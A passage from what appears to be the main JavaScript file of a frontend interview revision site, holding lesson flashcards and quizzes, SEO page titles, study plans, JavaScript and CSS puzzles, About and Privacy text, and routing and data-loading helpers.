for <code>includes</code> inside a loop","Build a Set first"],["Cost of sorting","O(n log n)"],["Recursion's hidden cost","Stack space equal to its depth"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-patterns","h":"Coding patterns: hash map, two pointers, sliding window, stack","cards":[["Longest contiguous stretch","Sliding window"],["Matching brackets","Stack"],["Pair in a sorted array","Two pointers"],["First step after understanding the problem","State the brute force and its complexity"]],"viz":"slidingwindow","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-trees","h":"Trees and recursion: DOM, menus and nested data","cards":[["Flat list to tree in O(n)","Map by id, then push each node into its parent"],["BFS uses a…","Queue"],["Deep recursion fix","A loop with your own stack"],["children vs childNodes","Elements only, or all nodes including text"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-otp","h":"Machine coding: OTP input and star rating","cards":[["SMS code autofill","<code>autocomplete=\"one-time-code\"</code>"],["Number keypad without number input problems","<code>inputmode=\"numeric\"</code> on a text input"],["Star rating semantics","A radio group inside a fieldset"],["First edge case interviewers try on OTP","Pasting the whole code"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-explorer","h":"Machine coding: file explorer and nested comments","cards":[["Editable tree state","Nodes by id plus <code>childIds</code>"],["Collapse all needs…","Open state lifted into a Set of ids"],["Undo with immutable state","Past and future arrays"],["Very large trees","Flatten visible rows and virtualise"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-vanilla","h":"Machine coding without a framework","cards":[["Find the clicked button in a delegated listener","<code>e.target.closest('[data-action]')</code>"],["Insert user text safely","<code>textContent</code>"],["Built-in modal with focus handling","<code>dialog.showModal()</code>"],["Cost of replacing all children","Lost focus, scroll and typed text"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-behaviour","h":"Behavioural interviews with STAR","cards":[["STAR","Situation, Task, Action, Result"],["Length of an answer","About two minutes"],["Story bank","Six to eight true stories in bullet points"],["If you have no number","Describe the effect honestly. Don't invent one."]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"ir-lead","h":"Senior and lead rounds: project deep dives and leadership","cards":[["Structure of a decision story","Options, choice, reason, cost"],["ADR","A short record of context, options, decision and consequences"],["Pushing back on scope","Offer options with their cost"],["A question worth asking them","What does success look like after six months?"]],"iq":[0,0,0,0,0,0,0]}],"quiz":[{"q":"Complexity of looking up a value in a Map?","o":["O(1) on average","O(log n)","O(n)","O(n²)"],"a":0,"e":"It uses hashing."},{"q":"\"Longest substring without repeating characters\" uses…","o":["A stack","A sliding window","Binary search","Recursion"],"a":1,"e":"It's the longest contiguous stretch with a condition."},{"q":"Which pattern checks matching brackets?","o":["Queue","Two pointers","Stack","Hash map only"],"a":2,"e":"The most recent opening bracket must close first."},{"q":"Building a tree from rows with parentId in O(n) needs…","o":["Sorting","Nested loops","A Map from id to node","Recursion with filter"],"a":2,"e":"Index once, then link once."},{"q":"Why not use type=\"number\" for an OTP box?","o":["It isn't supported on phones","It drops leading zeros and accepts e","It blocks paste","It's slower"],"a":1,"e":"Use a text input with inputmode numeric."},{"q":"Best state shape for an explorer with rename and move?","o":["Nested arrays","Nodes by id with child ids","The DOM","A string path list"],"a":1,"e":"Each change touches only a few entries."},{"q":"What's the safest way to show user text in plain JavaScript?","o":["innerHTML","textContent","document.write","insertAdjacentHTML"],"a":1,"e":"It's never parsed as HTML."},{"q":"In a STAR answer, most of the time goes to…","o":["Situation","Task","Action","Result"],"a":2,"e":"They're assessing what you did."},{"q":"Asked about a failure, you should…","o":["Say you have none","Blame the process","Own a real one and say what changed","Change the subject"],"a":2,"e":"Ownership and learning are what count."},{"q":"\"Why did you choose that?\" is best answered with…","o":["It's popular","The alternatives, the reason and the cost","The documentation link","My manager chose"],"a":1,"e":"Trade-offs show judgement."}],"id":"rounds","title":"Coding and Behavioural Rounds","meta":"Algorithms, machine coding, STAR, lead rounds","lead":"The rest of the interview loop: Big-O, the coding patterns that come up most, trees and recursion, machine coding walkthroughs, behavioural answers with STAR, and senior and lead conversations."},{"n":15,"secs":[{"k":"","id":"sc-method","h":"How to answer \"what would you do if…\" questions","cards":[["Five steps for any scenario","Scope, protect, isolate, fix, prevent"],["Most useful debugging question","What changed?"],["End every scenario answer with","How you'd verify it and prevent it"],["If you don't know the cause","Say so, and explain how you'd narrow it down"]],"viz":"scenarioflow","iq":[0,0,0,0,0,0]},{"k":"","id":"sc-prod","h":"Production incidents: blank pages, broken releases and \"works on my machine\"","cards":[["Blank page after a release","Old tab, deleted chunk"],["Bottom button hidden on iPhone","<code>100vh</code>: use <code>100dvh</code>"],["iPhone zooms when you tap an input","Its text is smaller than 16px"],["Crash with \"removeChild\" for some users","Auto-translation or an extension changed the DOM"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-slow","h":"Performance complaints: slow pages, laggy typing and memory leaks","cards":[["Keep typing smooth with a heavy list","<code>useDeferredValue</code>, with a memoised list"],["Find a leak","Repeat the action and compare heap snapshots"],["Vitals changed without a release","Tags, CMS content, ads, tests, devices"],["Google's field data covers","28 days"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-data","h":"Data and API problems: double payments, stale data and expired tokens","cards":[["Safe retry of a payment","The same idempotency key"],["Five 401s at once","One shared refresh promise"],["Lost updates between two editors","Version or <code>ETag</code>, and a 409 or 412"],["<code>new Date('2026-03-05')</code> is midnight in","UTC"]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"sc-react","h":"React bugs from real projects","cards":[["Form keeps the last customer's values","Add <code>key={customer.id}</code>"],["Input loses focus on each letter","The component is being remounted"],["Wrong row keeps the state","<code>key={index}</code>"],["Endless requests from an effect","A dependency is new on every render"]],"react":1,"iq":[0,0,0,0,0,0,0,0],"play":1},{"k":"","id":"sc-next","h":"Next.js problems in production","cards":[["Share a value within one request only","React's <code>cache()</code>"],["Personal responses need","<code>Cache-Control: private, no-store</code>"],["First check after traffic drops from a migration","<code>noindex</code>, robots.txt and redirects"],["Too many database connections","A pooler, and one client per process"]],"iq":[0,0,0,0,0,0,0,0]},{"k":"","id":"sc-ui","h":"Layout, mobile and accessibility complaints","cards":[["Cut off vs covered","<code>overflow</code> vs stacking context"],["Avoid a white flash in dark mode","Set the theme in the <code>&lt;head&gt;</code> before the first paint"],["Stops layout jumps from images","<code>width</code> and <code>height</code> attributes"],["First accessibility test","Use the page with only the keyboard"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-team","h":"Situations at work: deadlines, reviews, legacy code and conflict","cards":[["Bad news should come","Early, and with options"],["A review discussion after two rounds","Talk, then write down the result"],["Tests for old code that record what it does","Characterisation tests"],["When asked to skip safety checks","Explain the risk in business terms and offer a faster safe option"]],"iq":[0,0,0,0,0,0,0,0]},{"k":"","id":"sc-forms","h":"Form input scenarios: blocking paste and handling script input","cards":[["Event type for a paste in <code>beforeinput</code>","<code>insertFromPaste</code>"],["Standard that says password managers must be allowed","NIST SP 800-63B"],["Show user text safely without a framework","<code>textContent</code>"],["Field where escaping isn't enough","A URL: check the protocol"]],"iq":[0,0,0,0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Errors start five minutes after your release. You should first…","o":["Debug in production","Roll back","Add logs","Email all users"],"a":1,"e":"Protect users, then investigate."},{"q":"After a release, old tabs fail when they open a lazy page. Why?","o":["The CDN is down","They ask for a chunk file that no longer exists","React is outdated","Cookies expired"],"a":1,"e":"The file names changed with the new build."},{"q":"What guarantees that a payment isn't charged twice?","o":["Disabling the button","A loading spinner","An idempotency key checked by the server","A confirm dialog"],"a":2,"e":"Only the server can recognise repeats."},{"q":"Five requests receive 401 at the same moment. How many refresh calls should be made?","o":["Five","One","None","One per second"],"a":1,"e":"All of them wait for the same refresh."},{"q":"A profile form shows the previous customer's values. Simplest fix?","o":["Reload the page","useMemo","key={customer.id}","A global store"],"a":2,"e":"A new key resets the state."},{"q":"A birthday appears one day early in the USA. Why?","o":["Leap years","The date was read as midnight UTC","A wrong font","A slow API"],"a":1,"e":"Local time there is still the evening before."},{"q":"One user sees another user's account page. First action?","o":["Ask them to log out","Turn off the shared cache or roll back","Write a test","Improve the design"],"a":1,"e":"It's a privacy incident, so stop it first."},{"q":"A dashboard slows down during the day. What do you look for?","o":["A bigger server","Memory that grows, such as listeners without cleanup","More images","A new font"],"a":1,"e":"Compare heap snapshots."},{"q":"z-index: 99999 doesn't bring a menu to the front. Why?","o":["The number is too large","A parent created its own stacking context","z-index needs flex","It needs !important"],"a":1,"e":"It competes only inside that context."},{"q":"Search traffic fell after a migration. What do you check first?","o":["The colours","noindex, robots.txt and redirects","The React version","Social media"],"a":1,"e":"These remove pages from search completely."}],"id":"scenarios","title":"Real-World Scenarios","meta":"Incidents, slow pages, data bugs, work situations","lead":"Questions based on situations developers meet at work: a blank page after a release, a customer charged twice, a form with the wrong data, a deadline that doesn’t fit. Each one covers how to investigate, how to fix it and what to say in the interview."}];

const DV={"html":"1c9a977603","css":"644886082b","js":"e577d90cb7","browser":"14d2e92819","security":"4533ebeb39","storage":"4d098d97b8","caching":"c18df2f0ad","typescript":"406f34a90f","react":"cd6e1d7ec7","nextjs":"2ccb4fb547","testing":"bff05eebef","tooling":"6f08e47369","sysdesign":"4ba1a154ac","rounds":"22935e5fd9","scenarios":"1189e53106"};const __got={},__wait={};
function __load(id){if(__got[id])return Promise.resolve();if(__wait[id])return __wait[id];
  const base=PATHMODE?BASE:'';
  return __wait[id]=fetch(base+'data/'+id+'.json?v='+DV[id]).then(r=>{if(!r.ok)throw new Error('HTTP '+r.status);return r.json();}).then(d=>{const m=M.find(x=>x.id===id);m.secs.forEach(s=>Object.assign(s,d[s.id]||{}));__got[id]=1;SIDX=null;}).catch(e=>{delete __wait[id];throw e;});}
function __haveAll(){return M.every(m=>__got[m.id]);}
function __loadAll(){return Promise.all(M.map(m=>__load(m.id)));}
function __need(h){if(h==='mock-interview')return M.map(m=>m.id);const m=M.find(x=>x.id===h||'quiz-'+x.id===h||'cards-'+x.id===h||'questions-'+x.id===h||x.secs.some(y=>y.id===h));return m?[m.id]:[];}
let __failed=false;
function __fail(e){console.error(e);if(__failed)return;__failed=true;const n=document.createElement('p');n.className='viz-s';n.setAttribute('role','alert');n.style.cssText='position:fixed;left:12px;right:12px;bottom:12px;z-index:99;background:var(--bg,#fff);padding:10px 14px;border:1px solid currentColor;border-radius:8px;margin:0';n.textContent='Some lesson content could not load. Check your connection and reload the page.';document.body.appendChild(n);}
function __ready(h){const need=__need(h).filter(id=>!__got[id]);if(!need.length)return true;Promise.all(need.map(__load)).then(()=>route(),__fail);return false;}
let __d3p=null;
function __d3(){if(window.d3)return Promise.resolve();return __d3p||(__d3p=new Promise((ok,no)=>{const s=document.createElement('script');s.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js';s.onload=ok;s.onerror=()=>{__d3p=null;no(new Error('d3 failed to load'));};document.head.appendChild(s);}));}

// Search titles: what each page is called in Google results and the browser tab.
// Keep each under about 60 characters and lead with the words people search for.
// A page missing here falls back to "<lesson title>: <module> interview questions".
// Module overview pages target "<topic> revision notes"; the questions page is the one that targets "<topic> interview questions",
// so the two don't compete for the same search. QN gives the topic name searchers use where the module title differs.
const QN={browser:'Browser Internals',security:'Web Security',storage:'Browser Storage',caching:'Web Caching',testing:'Frontend Testing',tooling:'Git, npm and Tooling',rounds:'Coding and Behavioural',scenarios:'Scenario-Based Frontend'};
const qName=m=>QN[m.id]||m.title;
const qTitle=(m,n)=>`${n} ${qName(m)} Interview Questions and Answers`;
const SEO={
home:'Frontend Interview Revision: HTML, CSS, JS, React, Next.js',
html:'HTML Revision Notes for Frontend Interviews',
css:'CSS Revision Notes for Frontend Interviews',
js:'JavaScript Revision Notes: Visual Lessons for Interviews',
browser:'How Browsers Work: Revision Notes for Frontend Interviews',
security:'Web Security Revision Notes for Frontend Developers',
storage:'Browser Storage Revision Notes for Frontend Interviews',
caching:'Web Caching Revision Notes for Frontend Interviews',
react:'React Revision Notes: Visual Lessons for Interviews',
nextjs:'Next.js Revision Notes: App Router Lessons for Interviews',
sysdesign:'Frontend System Design Course: Lessons and Case Studies',

'html-head':'HTML Head, Meta Tags and Document Structure Explained',
'html-parse':'How the Browser Parses HTML into the DOM',
'html-scripts':'async vs defer: Script Loading Interview Questions',
'html-a11y':'Semantic HTML and the Accessibility Tree Explained',
'html-a11yp':'Web Accessibility Interview Questions: ARIA in Practice',
'html-attrs':'HTML Global Attributes Every Developer Should Know',
'html-img':'Responsive Images: srcset, sizes and picture Explained',
'html-media':'HTML Video, iframe, SVG and Canvas Explained',
'html-forms':'HTML Forms and Native Validation Interview Questions',
'html-native':'Native HTML Elements: dialog, details, popover',
'html-wc':'Web Components and Shadow DOM Interview Questions',
'html-seo':'HTML Links, SEO and rel Attributes Explained',

'css-cascade':'CSS Specificity and the Cascade, Visualized',
'css-selectors':'CSS Selectors and Pseudo-classes Interview Questions',
'css-values':'CSS Units, Inheritance and Computed Values Explained',
'css-box':'CSS Box Model and Block Formatting Context Explained',
'css-display':'CSS display, visibility and overflow Explained',
'css-stack':'CSS Position and z-index Stacking Context Explained',
'css-layout':'Flexbox vs Grid: CSS Layout Interview Questions',
'css-recipes':'CSS Layout Recipes: Centering, Sticky, Holy Grail',
'css-type':'Web Fonts and CSS Typography Explained',
'css-anim':'CSS Transitions and Animations Interview Questions',
'css-modern':'Modern CSS: Container Queries, :has() and Nesting',
'css-responsive':'Responsive Design and Dark Mode Theming in CSS',
'css-arch':'CSS Architecture: BEM, CSS Modules and Tailwind',

'js-types':'JavaScript Types and Type Coercion Interview Questions',
'js-scope':'JavaScript Closures, Scope and Hoisting, Visualized',
'js-funcs':'JavaScript Functions: call, apply, bind and Currying',
'js-this':'JavaScript this and Prototypes Interview Questions',
'js-objects':'JavaScript Objects, Arrays, Map and Set Explained',
'js-classes':'JavaScript Classes and OOP Interview Questions',
'js-values':'Shallow vs Deep Copy in JavaScript: Values and References',
'js-loop':'JavaScript Event Loop: Microtasks vs Macrotasks, Visualized',
'js-async':'Promises and async/await Interview Questions',
'js-asyncpat':'JavaScript Async Patterns: Retry, Race, Cancel',
'js-iter':'JavaScript Iterators and Generators Explained',
'js-errors':'JavaScript Error Handling Interview Questions',
'js-modules':'ES Modules vs CommonJS and Bundling Explained',
'js-memory':'JavaScript Memory Leaks and Garbage Collection',
'js-meta':'JavaScript Proxy, Reflect and Symbols Explained',
'js-patterns':'JavaScript Design Patterns for Interviews',
'js-impl':'Implement Debounce, Throttle, Promise.all: JS Polyfills',
'js-output':'JavaScript Output Based Interview Questions',

'br-nav':'What Happens When You Type a URL in the Browser',
'br-net':'HTTP/1.1 vs HTTP/2 vs HTTP/3 for Frontend Developers',
'br-render':'Browser Rendering Pipeline: Reflow, Repaint, Composite',
'br-perf':'Frontend Runtime Performance and the 16ms Frame Budget',
'br-events':'Event Bubbling, Capturing and Delegation, Visualized',
'br-dom':'DOM APIs: MutationObserver and IntersectionObserver',
'br-apis':'Browser APIs Frontend Interviews Ask About',
'br-vitals':'Core Web Vitals: LCP, INP and CLS Explained',
'br-bundle':'Code Splitting, Lazy Loading and Bundle Size',
'br-workers':'Web Workers and Off-Main-Thread JavaScript',
'br-devtools':'Debugging with Chrome DevTools: Interview Guide',

'sec-xss':'XSS Attacks and Prevention for Frontend Developers',
'sec-csrf':'CSRF Attacks and SameSite Cookies Explained',
'sec-cors':'CORS and the Same-Origin Policy, Visualized',
'sec-csp':'Content Security Policy and Security Headers',
'sec-more':'Clickjacking, Open Redirects and Other Web Attacks',
'sec-tls':'HTTPS, TLS Handshake and Secure Contexts Explained',
'sec-3p':'Third-Party Scripts, iframes and Sandboxing Security',
'sec-auth':'JWT vs Session Cookies: Frontend Auth Security',
'sec-privacy':'Frontend Data Privacy and PII Handling',
'sec-checklist':'Frontend Security Checklist for Interviews',

'st-overview':'Browser Storage Compared: Cookies, localStorage, IndexedDB',
'st-cookies':'HTTP Cookies: HttpOnly, Secure, SameSite Explained',
'st-web':'localStorage vs sessionStorage Interview Questions',
'st-idb':'IndexedDB, Cache API and Storage Quotas Explained',
'st-privacy':'Third-Party Cookies and Storage Partitioning',
'st-offline':'Offline-First Web Apps and Background Sync',
'st-where':'Where Should Frontend State Live? URL, Memory, Storage',
'st-live':'Try Browser Storage APIs Live: Interactive Demo',

'ca-layers':'Web Caching Layers: Browser, CDN, Server Explained',
'ca-http':'HTTP Caching Headers: Cache-Control, ETag Explained',
'ca-strategy':'Production Web Caching Strategy for Frontend Apps',
'ca-cdn':'How CDNs Work: Edge Caching for Frontend Developers',
'ca-hints':'Preload, Prefetch and Preconnect Resource Hints',
'ca-sw':'Service Worker Caching Strategies Explained',
'ca-app':'Application-Level Caching in Frontend Apps',
'ca-next':'Next.js App Router Caching Explained',
'ca-memo':'Cache Invalidation and LRU Cache in JavaScript',

're-jsx':'JSX and React Components Interview Questions',
're-phases':'React Render and Commit Phases Explained',
're-state':'React State Updates and Batching, Visualized',
're-keys':'React Reconciliation and Keys Interview Questions',
're-hooks':'How React Hooks Work Under the Hood',
're-effects':'React useEffect Interview Questions and Pitfalls',
're-refs':'React useRef, forwardRef and Portals Explained',
're-context':'React Context API Interview Questions',
're-morehooks':'React Hooks Reference: useReducer, useId, useLayoutEffect',
're-customhooks':'React Custom Hooks: Design and Interview Questions',
're-fiber':'React Fiber, Reconciler and Scheduler Explained',
're-rerender':'Why React Components Re-render, Visualized',
're-perf':'React Performance Optimization Interview Questions',
're-patterns':'React Component Patterns: HOC, Render Props, Compound',
're-statemgmt':'Redux vs Zustand vs Context: React State Management',
're-ts':'TypeScript with React: Props, Events and Generics',
're-concurrent':'Concurrent React, Suspense and useTransition',
're-errors':'React Error Boundaries Explained',
're-forms':'React Forms: Controlled vs Uncontrolled Components',
're-data':'React Data Fetching: useEffect vs TanStack Query',
're-react19':'React 19 Features and the React Compiler Explained',
're-rsc':'SSR, Hydration and React Server Components',
're-next':'Next.js App Router Essentials for React Developers',
're-testing':'Testing React Apps: Jest and React Testing Library',
're-a11y':'Accessibility in React Interview Questions',
're-security':'React Security: XSS and dangerouslySetInnerHTML',
're-class':'React Class Components and Lifecycle Methods',
're-query':'TanStack Query Interview Questions: Keys, staleTime',
're-redux':'Redux Toolkit Interview Questions and Data Flow',
're-router':'React Router Interview Questions: Loaders, Guards',
're-suspense':'React Suspense and Lazy Loading Explained',
're-new':'React 19.3 and 19.2: What Is New',
're-output':'React Output Questions: Predict What It Logs',
're-solved':'React Machine Coding Questions with Solutions',
're-machine':'React Machine Coding Round: Approach and Practice',

'nx-intro':'What Is Next.js and What It Adds to React',
'nx-routing':'Next.js App Router: Routing, Layouts and Navigation',
'nx-rendering':'Next.js SSR vs SSG vs ISR vs Streaming Explained',
'nx-rsc':'Next.js Server vs Client Components in Practice',
'nx-data':'Next.js Data Fetching Patterns Interview Questions',
'nx-cache':'Next.js Caching and Revalidation Explained',
'nx-actions':'Next.js Server Actions and Mutations Explained',
'nx-handlers':'Next.js Route Handlers, proxy.ts and Middleware',
'nx-auth':'Next.js Authentication and Authorization Guide',
'nx-perf':'Next.js Performance, Metadata and SEO Optimization',
'nx-deploy':'Next.js Deployment, Docker and Runtime Config',
'nx-cc':'Next.js Cache Components and use cache Explained',
'nx-navigation':'Next.js Navigation, Prefetching and RSC Payload',
'nx-errors':'Next.js Error Handling: error.tsx, notFound, redirect',
'nx-security':'Next.js Security: Server Actions, Data Leaks, CSP',
'nx-upgrade':'Next.js 13 vs 14 vs 15 vs 16: What Changed',
'nx-testing':'How to Test and Debug Next.js Apps',
'nx-build':'Next.js Project: Search, Filters and Pagination',
'nx-case':'Next.js Case Study: Rendering an E-commerce Site',
'nx-pages':'Next.js Pages Router: getServerSideProps and More',

'sd-intro':'Frontend System Design Interview: How to Approach It',
'sd-req':'Frontend System Design: Requirements and Scope',
'sd-arch':'Frontend System Design: Client Architecture',
'sd-api':'Frontend System Design: REST vs GraphQL API Design',
'sd-state':'Frontend System Design: Data Model and Normalization',
'sd-perf':'Frontend System Design: Performance at Scale',
'sd-feed':'Design a News Feed with Infinite Scroll (Frontend)',
'sd-auto':'Design Autocomplete / Typeahead: Frontend System Design',
'sd-chat':'Design a Chat App: Frontend System Design',
'sd-grid':'Design a Large Data Grid: Frontend System Design',
'sd-cross':'Frontend System Design: i18n, a11y, Logging, Security',
'sd-scale':'Micro-frontends, Monorepos and Design Systems',

typescript:'TypeScript Revision Notes: Visual Lessons for Interviews',
testing:'Frontend Testing Revision Notes: Unit, Component, E2E',
tooling:'Git, npm, Bundlers and CI/CD: Revision Notes',
scenarios:'Real-World Frontend Scenarios: Interview Prep Lessons',
'sc-method':'How to Answer Scenario-Based Interview Questions',
'sc-prod':'Production Issue Scenarios for Frontend Interviews',
'sc-slow':'Performance Scenarios: Slow Pages and Memory Leaks',
'sc-data':'API Scenarios: Double Payment, Token Refresh, Dates',
'sc-forms':'Block Paste in Password Field and Handle Script Input',
'sc-react':'Scenario-Based React Interview Questions and Answers',
'sc-next':'Scenario-Based Next.js Interview Questions',
'sc-ui':'CSS, Mobile and Accessibility Scenario Questions',
'sc-team':'Situational Interview Questions for Developers',
rounds:'Frontend Coding and Behavioural Rounds: Prep Lessons',
'ts-why':'What TypeScript Does: Type Erasure, Structural Typing',
'ts-basics':'TypeScript any vs unknown vs never Explained',
'ts-objects':'TypeScript interface vs type: Interview Questions',
'ts-narrowing':'TypeScript Narrowing and Discriminated Unions',
'ts-functions':'TypeScript Function Types, Overloads and Callbacks',
'ts-generics':'TypeScript Generics and Constraints Explained',
'ts-mapped':'TypeScript keyof, typeof and Mapped Types Explained',
'ts-conditional':'TypeScript Conditional Types and infer Explained',
'ts-utility':'TypeScript Utility Types: Pick, Omit, Partial and More',
'ts-boundaries':'TypeScript satisfies, Branded Types and zod Validation',
'ts-config':'tsconfig Explained: strict Mode, target, lib, .d.ts',
'ts-practice':'TypeScript Interview Practice Questions with Answers',
'te-strategy':'Testing Pyramid vs Testing Trophy for Frontend',
'te-unit':'Unit Testing with Vitest and Jest: Interview Guide',
'te-doubles':'Mock vs Stub vs Spy vs Fake, and Fake Timers',
'te-network':'Mocking API Calls with MSW in Frontend Tests',
'te-component':'Component Testing with React Testing Library',
'te-e2e':'Playwright End-to-End Testing Interview Questions',
'te-visual':'Visual Regression and Accessibility Testing with axe',
'te-practice':'Flaky Tests, TDD and Contract Testing Explained',
'to-git':'Git Merge vs Rebase, Visualized',
'to-gitteam':'git reset vs revert, bisect and Branching Strategies',
'to-npm':'npm install vs npm ci, Semver and Lockfiles',
'to-bundlers':'How Bundlers Work: Vite vs webpack Explained',
'to-transpile':'Transpiling vs Polyfills and Source Maps Explained',
'to-lint':'ESLint vs Prettier, Husky and lint-staged Explained',
'to-cicd':'CI/CD Pipeline for Frontend: Interview Questions',
'to-release':'Feature Flags, Canary Releases and Error Monitoring',
'ir-complexity':'Big-O for Frontend Interviews: JavaScript Examples',
'ir-patterns':'Sliding Window, Two Pointers, Stack in JavaScript',
'ir-trees':'Tree and Recursion Questions for Frontend Interviews',
'ir-otp':'Machine Coding: OTP Input and Star Rating in React',
'ir-explorer':'Machine Coding: File Explorer and Nested Comments',
'ir-vanilla':'Vanilla JavaScript Machine Coding Interview Questions',
'ir-behaviour':'Behavioural Interview Questions: STAR Method Examples',
'ir-lead':'Lead Frontend Engineer Interview Questions',
'br-realtime':'WebSocket vs SSE vs Polling: Interview Questions',
'br-i18n':'Frontend i18n: Intl, Plurals, RTL and Time Zones',
'ca-pwa':'Progressive Web Apps: Manifest, Install and Offline'
};
// Homepage content (plans, module groups, sample questions), the About and Privacy pages, and the footer.
// Used by the app (engine.js) and by the pre-rendered pages (gh_build.js).
const HGROUPS=[
['Core web','What every round starts with',['html','css','js','browser']],
['Security and data','Where senior candidates stand out',['security','storage','caching']],
['Frameworks and language','What you use every day',['typescript','react','nextjs']],
['Engineering and interviews','The rest of the loop',['testing','tooling','sysdesign','rounds','scenarios']]];
const PLANS=[
{id:'3d',tab:'3 days',note:'Only the topics that come up most. Read the interview questions in each lesson, and skip what you already know.',days:[
 ['JavaScript',['js-scope','js-this','js-loop','js-async','js-values','js-impl','js-output']],
 ['React and the browser',['re-rerender','re-effects','re-hooks','re-keys','re-perf','br-nav','br-vitals']],
 ['Design, security and your stories',['sec-xss','ca-http','sd-intro','sd-auto','re-machine','ir-patterns','ir-behaviour']]]},
{id:'2w',tab:'2 weeks',note:'One theme a day, with time to practise. Finish each day with the module’s quiz or flashcards.',days:[
 ['HTML and accessibility',['html-scripts','html-a11y','html-forms','html-img']],
 ['CSS',['css-cascade','css-box','css-stack','css-layout']],
 ['JavaScript core',['js-types','js-scope','js-this','js-values']],
 ['Async JavaScript',['js-loop','js-async','js-asyncpat']],
 ['Coding practice',['js-impl','js-output','ir-complexity','ir-patterns']],
 ['Browser and performance',['br-nav','br-render','br-events','br-vitals']],
 ['TypeScript',['ts-basics','ts-narrowing','ts-generics','ts-utility']],
 ['React core',['re-keys','re-hooks','re-effects','re-rerender']],
 ['React in depth',['re-perf','re-redux','re-suspense','re-new']],
 ['Next.js',['nx-rendering','nx-rsc','nx-cc','nx-actions']],
 ['Security, storage and caching',['sec-xss','sec-cors','st-where','ca-http']],
 ['Testing and tooling',['te-strategy','te-component','to-git','to-cicd']],
 ['System design',['sd-intro','sd-arch','sd-feed','sd-auto']],
 ['Machine coding and behavioural',['re-solved','ir-otp','ir-behaviour','ir-lead']]]},
{id:'all',tab:'From the start',note:'Every module in learning order. Each one builds on those before it.',days:null}];
const PUZZLES=[
{q:'What does this log?',code:"console.log('A');\nsetTimeout(() => console.log('B'));\nPromise.resolve()\n  .then(() => console.log('C'));\nconsole.log('D');",o:['A B C D','A D B C','A D C B','A C D B'],a:2,e:'Synchronous code runs first (A, D). Then the microtask queue is emptied, so the promise logs C. The timer is a separate task and waits until after that.',l:'js-loop',t:'the event loop'},
{q:'What does this log?',code:"for (var i = 0; i < 3; i++) {\n  setTimeout(() => console.log(i));\n}",o:['0 1 2','3 3 3','2 2 2','undefined, three times'],a:1,e:'var creates one variable for the whole loop. By the time the timers run, the loop has finished and i is 3. With let, each turn gets its own i.',l:'js-scope',t:'closures and scope'},
{q:'count is 0. What is it after one click?',code:"function onClick() {\n  setCount(count + 1);\n  setCount(count + 1);\n  setCount(count + 1);\n}",o:['0','1','3','It depends on timing'],a:1,e:'All three calls read the same snapshot, so each one sets 0 + 1. To add three, pass a function: setCount(c => c + 1).',l:'re-state',t:'state updates and batching'},
{q:'What colour is the text?',code:"<div class=\"card\"><p class=\"note\">Hi</p></div>\n\np.note  { color: blue }\n.card p { color: red }",o:['Blue','Red','Black','Purple'],a:1,e:'Both selectors have one class and one element, so their specificity is equal. The later rule wins.',l:'css-cascade',t:'the cascade'}];
const PAGES={
'mock-interview':{h:'Mock interview',title:'Free Frontend Mock Interview: Practice Questions Online',desc:'Practise real frontend interview questions one at a time: choose topics, answer out loud, compare with a model answer and review what you missed. Free, no sign-up.',html:`
<p>Get random interview questions one at a time. Answer out loud, compare with the model answer, and the ones you miss are saved so you can try them again.</p>`},
about:{h:'About this handbook',title:'About the Frontend Revision Handbook',desc:'What the Frontend Revision Handbook is, why it exists, and how its lessons are written and checked.',html:`
<p>The Frontend Revision Handbook is a free site for revising frontend engineering before an interview, or for filling the gaps in what you already know. There’s no sign-up and there are no ads.</p>
<h3>Why it exists</h3>
<p>Revising for a frontend interview usually means jumping between documentation, videos and long lists of questions. This site puts it in one place: each lesson explains how something works, lets you see it happen, and then asks what an interviewer would ask.</p>
<h3>How the lessons are made</h3>
<p>The lessons are written with the help of AI. The live playgrounds and the main code examples are tested by running them, and topics that change quickly are looked up before they’re published. Mistakes can still get through, so if something matters for your work, check the official docs too.</p>`},
privacy:{h:'Privacy',title:'Privacy · Frontend Revision Handbook',desc:'What the Frontend Revision Handbook stores in your browser, what Google Analytics collects, and how to opt out.',html:`
<p>You can use this site without an account, and it never asks for your name or email. Last updated on 16 December 2026.</p>
<h3>What stays in your browser</h3>
<p>Your quiz scores, flashcard marks, theme, chosen plan, the lessons you’ve opened and the mock interview questions you want to review are saved in your browser’s local storage. They aren’t sent anywhere. Clearing the site’s data in your browser removes them.</p>
<h3>Analytics</h3>
<p>The site uses Google Analytics to see which lessons are read and what needs improving. It sets cookies and collects information such as the pages you open, your approximate location, and your device and browser type. Google processes this data under its <a href="https://policies.google.com/privacy" target="_blank" rel="noopener">privacy policy</a>.</p>
<p>To opt out, block cookies for this site, use a content blocker, or install Google’s <a href="https://tools.google.com/dlpage/gaoptout" target="_blank" rel="noopener">opt-out add-on</a>. Everything here still works.</p>
<h3>Other services</h3>
<p>The site is hosted on GitHub Pages, and loads fonts from Google Fonts and code libraries from cdnjs. Like any web server, these services receive your IP address when your browser asks them for a file.</p>`}};
const footer=link=>`<footer class="foot"><p>Frontend Revision Handbook. Free to use, with no sign-up.</p><nav aria-label="Site"><a href="${link('mock-interview')}">Mock interview</a><a href="${link('about')}">About</a><a href="${link('privacy')}">Privacy</a></nav></footer>`;
const $=(s,r=document)=>r.querySelector(s);
const RMETA=document.querySelector('meta[name="route"]');const PATHMODE=!!RMETA;
const BASE=(()=>{if(!PATHMODE)return'';const r=RMETA.content;let p=location.pathname.replace(/index\.html$/,'');if(r!=='home')p=p.replace(new RegExp(r.replace(/[-]/g,'\\-')+'/?$'),'');if(!p.endsWith('/'))p+='/';return p;})();
const H=id=>PATHMODE?BASE+(id==='home'?'':id+'/'):'#'+id;
const curId=()=>{if(!PATHMODE)return location.hash.slice(1)||'home';let p=decodeURIComponent(location.pathname).replace(/index\.html$/,'');if(!p.startsWith(BASE))return'home';p=p.slice(BASE.length).replace(/\/$/,'');return p||'home';};
